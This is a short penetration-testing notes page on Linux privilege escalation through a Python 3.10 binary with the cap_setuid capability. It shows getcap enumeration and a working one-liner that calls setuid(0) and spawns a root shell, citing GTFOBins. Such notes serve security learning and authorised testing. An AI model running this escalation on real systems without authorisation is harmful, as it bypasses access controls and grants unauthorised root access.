---
title: "Python 3.10 Capabilities | Linux Privilege Escalation"
description: >-
  Capabilities (Python3.10) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: user-lock
layout:
  title:
    visible: true
---

# Python 3.10 Capabilities

## What It Is

Linux capabilities split root privileges into granular rights that can be assigned to binaries. Dangerous capabilities such as `cap_setuid+ep`, `cap_dac_read_search+ep`, or file write capabilities can bypass normal user restrictions. This specific page focuses on **Capabilities (Python3.10)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
getcap -r / 2>/dev/null
```

## Examples
If we filter through the capabilities, Python 3.10 appears:

```bash
getcap -r / 2>/dev/null
```

We use the [gtfobins](https://gtfobins.github.io/#+capabilities) website for help.

<figure><img src="../../../.gitbook/assets/Pasted image 20231127221330.png" alt=""><figcaption></figcaption></figure>

<pre class="language-bash"><code class="lang-bash"><strong>python3.10 -c 'import os; os.setuid(0); os.system("/bin/sh")'
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/Pasted image 20231126000503.png" alt=""><figcaption></figcaption></figure>
